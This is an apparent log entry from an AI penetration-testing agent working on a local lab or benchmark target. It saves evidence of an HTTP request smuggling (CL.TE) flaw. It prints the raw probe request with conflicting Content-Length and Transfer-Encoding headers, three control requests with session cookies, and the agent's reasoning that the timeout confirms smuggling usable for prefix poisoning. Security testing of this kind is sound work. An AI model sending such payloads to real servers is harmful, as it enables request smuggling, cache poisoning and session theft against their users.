# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","artifact_path":"/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/aispace/1_session_20261205_bdd6d/task_plan-task2ce8ac39-df51-43b5-9881-79200beb0895_clte_实验/tool_calls/1_do_http_request_clte_probe_v1/combined_output.txt","evidence_content":"主体: http://127.0.0.1:33068/login。动作: do_http_request packet 模式直发原始报文 (CL.TE 探测 tool_call_id call_00_huu4w02dkbozex981v5r0r3z; 对照 call_01_ze479frevm2csfh567vq5et9)。\nCL.TE 探测报文 (199 字节):\nPOST /login HTTP/1.1\nHost: 127.0.0.1:33068\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 4\nTransfer-Encoding: chunked\nConnection: keep-alive\n\n1\nZ\nQ\n观测: duration_ms=8002, response_received=false, transport_error=\"read first byte failed: read tcp 127.0.0.1:41986-\u003e127.0.0.1:33068: i/o timeout\" —— 8 秒超时无任何响应字节。\n三组对照 (同一端点、同一连接策略、同一 8s 超时):\n1) 纯 GET /login → 200, 3090 字节, 17ms;\n2) 仅 Content-Length: 27 的完整表单 POST → 302 /dashboard + Set-Cookie session=LEsg9Jre1vDf9IWsK6SHbrvEw6OCUTeIVQOel8JYZxU, 172ms;\n3) 仅 Transfer-Encoding: chunked (完整 chunk \"1b\" + 0 结束块) 的 POST → 302 /dashboard + Set-Cookie session=_O1NSkncQ414H2OOwlykRCxfERufyHH447wDe87bTrc, 193ms。\n控制含义: 单独 CL 与单独 TE 均被正常处理并快速响应, 唯 CL+TE 同时出现且 CL 小于 chunked 实际长度时挂起超时。这证明前端(haproxy)按 Content-Length=4 认为请求体已结束并等待后端响应, 而后端(Apache/Werkzeug)按 Transfer-Encoding: chunked 继续读取剩余 chunk, 双方对请求边界解析不一致 → CL.TE 方向确认。该超时是走私成立的典型信号, 可直接用于构造前缀投毒。","evidence_id":"clte_probe","identifier":"save_clte_evidence","state_delta":"{\"nodes\":[{\"id\":\"vuln:http://127.0.0.1:33068:clte\",\"type\":\"vulnerability\",\"attributes\":{\"type\":\"HTTP Request Smuggling CL.TE\",\"signal\":\"CL+TE conflict request times out 8s while CL-only 172ms and TE-only 193ms\",\"frontend\":\"haproxy:8001\",\"backend\":\"Apache/2.4.67 -\u003e Flask/Werkzeug\"}}],\"edges\":[{\"from\":\"http://127.0.0.1:33068\",\"type\":\"has_vulnerability\",\"to\":\"vuln:http://127.0.0.1:33068:clte\"}]}","tool_call_id":"call_00_huu4w02dkbozex981v5r0r3z","tool_name":"do_http_request"}
```

